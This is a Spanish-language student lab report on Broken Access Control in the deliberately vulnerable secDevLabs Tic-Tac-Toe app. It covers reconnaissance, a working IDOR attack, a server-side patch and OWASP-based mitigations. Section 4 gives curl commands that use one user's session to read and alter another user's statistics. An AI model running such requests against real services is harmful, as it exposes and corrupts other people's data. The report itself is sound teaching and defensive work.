# Taller 1: A01:2025 Broken Access Control

Asignatura: Diseño y Desarrollo de Software Seguro
Aplicación objetivo: Tic-Tac-Toe (secDevLabs, `a1/tictactoe`), Node.js/Express + MySQL 5.7
Ambiente: máquina virtual de VirtualBox indicada en el PDF del taller

## Infografía

![Infografía resumen](infographic.png)

## 1. Introducción

Hay Broken Access Control (A01 del OWASP Top 10) cuando el sistema no aplica los límites de lo que un usuario
autenticado puede hacer. Aquí el servidor autentica (valida el JWT de la cookie `tictacsession`) pero no
autoriza: acepta el nombre de usuario que envía el cliente. Cualquier usuario autenticado puede leer y
modificar los datos de otro (IDOR, escalada horizontal de privilegios).

## 2. Preparación del ambiente

Pasos según el PDF, en la máquina virtual (VirtualBox):

1. Instalar VirtualBox (<https://www.virtualbox.org/wiki/Downloads>) y verificar la instalación.
2. Descargar la imagen de la VM (10.2 GB) e importarla con *Import Appliance…*.
3. Abrir una terminal en la VM y entrar al directorio del ejercicio:
   ```bash
   cd /home/osboxes/Documents/secDevLabs/owasp-top10-2021-apps/a1/tictactoe
   make install
   ```
   Esto levanta dos servicios con docker-compose: la API Tic-Tac-Toe (puerto 10005) y la base de datos
   MySQL.
4. Abrir Firefox y registrar una cuenta en `http://localhost.:10005/create`, para confirmar que el alta
   de usuarios funciona antes de pasar al ataque.

<p align="center">
  <img src="evidence/01-make-install.png" alt="Captura 1: terminal con `make install` terminado" width="700">
  <br>
  <em>Captura 1: terminal con `make install` terminado</em>
</p>
<p align="center">
  <img src="evidence/02-two-users-login.png" alt="Captura 2: formulario &quot;Create account&quot; con el usuario de prueba `uner1`" width="700">
  <br>
  <img src="evidence/02-1-two-users-login.png" alt="Captura 2: mismo formulario con el usuario de prueba `user4321`" width="700">
  <br>
  <em>Captura 2: dos pruebas del formulario de registro en Firefox, con nombres de cuenta de prueba. Las
  cuentas que se usan en el resto del informe (`userLab1`, `userLab2`) se crean después, por línea de
  comandos (sección 4).</em>
</p>

## 3. Reconocimiento: superficie y vector de ataque

Con la pestaña Network de Firefox y el código fuente del cliente:

<p align="center">
  <img src="evidence/03-devtools-jwt-cookie.png" alt="Captura 3: pestaña Network de Firefox sobre `/home`, con las peticiones que dispara el cliente al cargar la página" width="700">
  <br>
  <em>Captura 3: pestaña Network de Firefox sobre `/home`, con las peticiones que dispara el cliente al cargar la página</em>
</p>

| Método | Ruta | Autenticación | Parámetro que controla el cliente |
|---|---|---|---|
| POST | `/create` | no | `username`, `password`, `passwordconf` |
| POST | `/login` | no | `username`, `password` → emite cookie `tictacsession` (JWT) |
| GET | `/statistics/data` | JWT | `user` (query) |
| POST | `/game` | JWT | `user`, `result` (body) |

- La cookie `tictacsession` es un JWT HS256 con payload `{"username":"…","iat":…,"exp":…}`, confirmado
  después al decodificarlo por terminal (Captura 4).
- El front (`sender.js`, `statistics.js`) decodifica el JWT en el navegador y envía el `username` como
  parámetro. El servidor lo usa sin verificarlo.
- Superficie: `GET /statistics/data` y `POST /game`.
- Vector: `user` llega directo a `SELECT … FROM Statistics WHERE username=?` y a
  `INSERT … ON DUPLICATE KEY UPDATE`.

Causa raíz en `src/app.js`: `verifyJWT` solo llama a `next()` si el token es válido y no guarda quién es el
usuario. `POST /game` usa `req.body.user` y `GET /statistics/data` usa `req.query.user`, ninguno comparado
con la sesión.

### 3.1 La vulnerabilidad según cada actor

| Actor | Qué espera | Qué ocurre |
|---|---|---|
| Usuario legítimo (víctima, `userLab2`) | Que solo él vea y modifique sus estadísticas. | Otro usuario registrado las lee y altera, y él no puede impedirlo ni enterarse. |
| Atacante (autenticado, `userLab1`) | Acceder solo a lo suyo con su JWT. | Cambia `user` y el servidor lo acepta. No rompe la autenticación: edita una petición. |
| Servidor | Decidir en cada petición si el sujeto puede acceder al recurso. | Comprueba que el token es válido, no que el recurso sea del sujeto. Toma el identificador del cliente como cierto. |
| Cliente (front) | Solo presentación. | Decide qué usuario enviar, una decisión de seguridad en un lugar que el atacante controla. |
| Operador | Datos íntegros y confianza de los usuarios. | No distingue una partida real de una inyectada: las peticiones tienen sesión válida y devuelven 200. |

## 4. Explotación (antes del parche)

En una terminal de la VM, con los dos usuarios ya creados desde el navegador (sección 2), capturar sus
cookies de sesión por línea de comandos:

```bash
BASE='http://localhost.:10005'

# Login y captura de la cookie de sesión
curl -s -c cookies1.txt "$BASE/login" --data-urlencode 'username=userLab1' --data-urlencode 'password=Passw0rd1'
curl -s -c cookies2.txt "$BASE/login" --data-urlencode 'username=userLab2' --data-urlencode 'password=Passw0rd2'

# Payload del JWT de userLab1
grep tictacsession cookies1.txt | awk '{print $7}' | cut -d. -f2 | tr '_-' '/+' | base64 -d
# {"username":"userLab1","iat":1796503165,"exp":1796506765}
```

`userLab2` juega 2 partidas legítimas (1 win, 1 lose). Después, con la sesión de `userLab1`:

**a) Lectura de datos ajenos (GET)**

```bash
curl -s -b cookies1.txt "$BASE/statistics/data?user=userLab2"
```
```json
{"chartData":[{"y":50,"label":"Wins"},{"y":0,"label":"Ties"},{"y":50,"label":"Loses"}],"numbers":{"games":2,"wins":1,"ties":0,"loses":1}}
```

<p align="center">
  <img src="evidence/04-get-read-attack.png" alt="Captura 4: terminal mostrando la lectura cruzada, con la cookie de `userLab1` leyendo datos de `userLab2`" width="700">
  <br>
  <em>Captura 4: terminal mostrando la lectura cruzada, con la cookie de `userLab1` leyendo datos de `userLab2`</em>
</p>

**b) Modificación de datos ajenos (POST)**: 5 derrotas inyectadas a `userLab2`

```bash
for i in 1 2 3 4 5; do
  curl -s -b cookies1.txt "$BASE/game" --data-urlencode 'user=userLab2' --data-urlencode 'result=lose'
done            # HTTP 200 en las 5 peticiones
curl -s -b cookies1.txt "$BASE/statistics/data?user=userLab2"
```
```json
{"chartData":[{"y":14.28…,"label":"Wins"},{"y":0,"label":"Ties"},{"y":85.71…,"label":"Loses"}],"numbers":{"games":7,"wins":1,"ties":0,"loses":6}}
```

<p align="center">
  <img src="evidence/05-post-write-attack.png" alt="Captura 5: terminal mostrando las 5 derrotas inyectadas y las estadísticas de `userLab2` alteradas" width="700">
  <br>
  <em>Captura 5: terminal mostrando las 5 derrotas inyectadas y las estadísticas de `userLab2` alteradas</em>
</p>

Resultado: `userLab1` leyó y alteró las estadísticas de `userLab2`, que pasaron de 2 juegos y 1 derrota a
7 juegos y 6 derrotas. El script `evil.sh` del repositorio repite esto 100 veces. Con las cadenas del PDF:

```bash
curl -s 'http://localhost.:10005/statistics/data?user=userLilian1' -b 'tictacsession=<JWT_USUARIO_1>'
curl -s -b 'tictacsession=<JWT_USUARIO_1>' 'http://localhost.:10005/game' --data-binary 'user=userLilian2&result=lose'
```

## 5. Impacto

| Actor | Impacto |
|---|---|
| Víctima | Pierde la fiabilidad de su historial y expone sus datos. Con datos reales (puntajes, saldos, pedidos) el mismo defecto daría acceso a ellos. |
| Atacante | Lee y escribe los datos de cualquier usuario cuyo nombre conozca. Los nombres son enumerables: `/create` responde "Username isn't available". El ataque es barato y automatizable. |
| Operador | Pierde la integridad de la base de datos y la confianza en las estadísticas. Es difícil de detectar porque las peticiones parecen legítimas. Según los datos, podría haber incumplimiento de normas de protección de datos. |
| Otros usuarios | Si las estadísticas alimentaran rankings o premios, el atacante podría manipular la competencia. |

Severidad en este laboratorio: media-alta. El alcance es acotado (estadísticas), pero el control de acceso queda
anulado para una escritura sobre datos ajenos. Con datos sensibles sería alta.

## 6. Propiedades del software vulneradas

| Propiedad | Justificación |
|---|---|
| Confidencialidad | `GET /statistics/data?user=userLab2` entrega datos de `userLab2` a otro usuario (§4a). |
| Integridad | `POST /game` con `user=userLab2` modifica registros ajenos: pasaron de 2 a 7 juegos sin su participación (§4b). |
| Autorización | La regla "cada usuario accede solo a sus datos" no se aplica en el servidor. |
| Trazabilidad | Los datos cambiados quedan a nombre de `userLab2` aunque la acción vino de `userLab1`. |
| Disponibilidad (secundaria) | Sin límite de tasa, la automatización (`evil.sh`) puede llenar el sistema de datos falsos. |

## 7. Principios de diseño incumplidos

Referencia: principios de Saltzer y Schroeder y OWASP Secure Design Principles.

| Principio | Cómo se incumple |
|---|---|
| Mediación completa | Se valida el token, pero no que el sujeto pueda acceder al recurso pedido (`user`). |
| Denegar por defecto | Si `user` no coincide con la sesión, el servidor permite en lugar de denegar. |
| Mínimo privilegio | Todo usuario autenticado puede leer y escribir los datos de todos los demás. |
| No confiar en la entrada del cliente | La identidad del recurso viene de un parámetro editable y de un front que decodifica el JWT. |
| Separación entre autenticación y autorización | `verifyJWT` solo autentica. No existe una capa de autorización. |
| No seguridad por oscuridad | Se suponía que nadie conocería otros nombres de usuario, pero son enumerables. |

## 8. Mitigación

### 8.1 Parche aplicado (`src/app.js`)

1. `verifyJWT` guarda la identidad verificada: `req.user = decoded.username`.
2. `POST /game` y `GET /statistics/data` comparan `user` con `req.user` y responden 403 si no coinciden.

```js
// verifyJWT
req.user = decoded.username          // la identidad sale del token firmado, no del cliente
next();

// /game y /statistics/data
if (user !== req.user){ return res.sendStatus(403) }
```

El front no cambia: ya envía su propio `username`.

<p align="center">
  <img src="evidence/06-patched-code.png" alt="Captura 6: código de `src/app.js` editado, con la comprobación `user !== req.user`" width="700">
  <br>
  <em>Captura 6: código de `src/app.js` editado, con la comprobación `user !== req.user`</em>
</p>

### 8.2 Verificación después del parche

En la VM, tras editar `src/app.js`, reconstruir solo la API y conservar la base de datos:

```bash
cd /home/osboxes/Documents/secDevLabs/owasp-top10-2021-apps/a1/tictactoe
docker-compose -f deployments/docker-compose.yml up -d --build api
```

Repetí la lectura cruzada desde la sesión de `userLab1`, y después pedí sus propios datos:

| Prueba | Resultado |
|---|---|
| `GET /statistics/data?user=userLab2` (sesión userLab1) | `Forbidden` (403) |
| `GET /statistics/data?user=userLab1` (propio, sesión userLab1) | 200, con sus propios datos |

No volví a ejecutar el `POST` de escritura después del parche, pero usa la misma comprobación
`user !== req.user` que el `GET`, así que el bloqueo aplica igual.

<p align="center">
  <img src="evidence/07-after-403.png" alt="Captura 7: terminal repitiendo la lectura cruzada tras el parche, bloqueada con `Forbidden`" width="700">
  <br>
  <em>Captura 7: terminal repitiendo la lectura cruzada tras el parche, bloqueada con `Forbidden`</em>
</p>
<p align="center">
  <img src="evidence/08-legitimate-use-ok.png" alt="Captura 8: terminal mostrando el acceso cruzado todavía bloqueado y la lectura de los propios datos de `userLab1` en 200" width="700">
  <br>
  <em>Captura 8: terminal mostrando el acceso cruzado todavía bloqueado y la lectura de los propios datos de `userLab1` en 200</em>
</p>

### 8.3 Técnicas de mitigación según marcos de referencia

Marcos: OWASP Top 10:2025 A01 (sección *How to prevent*), OWASP ASVS (autorización: V8 en ASVS 5.0, V4 en
4.0.3), OWASP Authorization Cheat Sheet y OWASP API Security Top 10 API1 (BOLA).

| # | Técnica | Marco | Por qué mitiga | En el laboratorio |
|---|---|---|---|---|
| 1 | Denegar por defecto | A01 / Authorization Cheat Sheet | Elimina el "permitir si no hay regla" que causó el IDOR. | 403 si `user !== req.user` |
| 2 | Tomar la identidad del token verificado, no de parámetros | ASVS / API1 BOLA | El atacante deja de elegir el usuario sobre el que opera. | `req.user = decoded.username` |
| 3 | Control de acceso centralizado (middleware) | A01 | Evita comprobaciones dispersas u olvidadas. | Propuesto: middleware `authorizeOwner` |
| 4 | Validación de entrada con lista blanca | ASVS | Reduce la superficie sobre `result` y `user`. | `win\|lose\|tie` |
| 5 | Registrar fallos de acceso y alertar si se repiten | A01 / A09 | Detecta ataques automatizados como `evil.sh`. | Propuesto: loguear los 403 |
| 6 | Limitar la tasa de peticiones | A01 | Frena la automatización y la enumeración. | Propuesto: `express-rate-limit` |
| 7 | Pruebas automatizadas de autorización (A no accede a B) | ASVS / SSDLC | Evita regresiones. | Propuesto: tests con dos usuarios |

## 9. Conclusiones y recomendaciones

Conclusiones:

1. La aplicación autentica pero no autoriza a nivel de objeto: es un IDOR horizontal (A01:2025). El fallo es de
   diseño: el cliente decide qué recurso se accede.
2. El ataque es trivial (cambiar un parámetro) y se reprodujo con `curl`: lectura y escritura de datos ajenos
   (§4), con efecto medido (2 → 7 juegos).
3. Se afectan confidencialidad e integridad (§5, §6) y se incumplen mediación completa, denegar por defecto y
   mínimo privilegio (§7).
4. El parche es pequeño (identidad desde el token y comprobación en el servidor) y se verificó: el acceso
   cruzado queda bloqueado (403/`Forbidden`) y la lectura de los propios datos sigue funcionando (§8.2).

Recomendaciones, por prioridad:

1. Quitar el parámetro `user` de la API y usar siempre la identidad de la sesión. Corrige la causa y evita que
   el error reaparezca.
2. Centralizar la autorización en un middleware y cubrirla con pruebas de dos usuarios.
3. Registrar los 403 y limitar la tasa de peticiones.

## Evidencia capturada

Todas las capturas están en `workshop/01-bac/evidence/`:

- [x] `evidence/01-make-install.png`: `make install` terminado en la terminal.
- [x] `evidence/02-two-users-login.png`, `evidence/02-1-two-users-login.png`: formulario de registro
      probado con dos cuentas de prueba.
- [x] `evidence/03-devtools-jwt-cookie.png`: pestaña Network de Firefox sobre `/home`.
- [x] `evidence/04-get-read-attack.png`: lectura cruzada de las estadísticas de `userLab2` con la sesión de `userLab1`.
- [x] `evidence/05-post-write-attack.png`: las 5 derrotas inyectadas y las estadísticas alteradas de `userLab2`.
- [x] `evidence/06-patched-code.png`: `src/app.js` editado con la comprobación `user !== req.user`.
- [x] `evidence/07-after-403.png`: la lectura cruzada repetida tras el parche, bloqueada con `Forbidden`.
- [x] `evidence/08-legitimate-use-ok.png`: la lectura de los propios datos de `userLab1` sigue en 200 tras el parche.
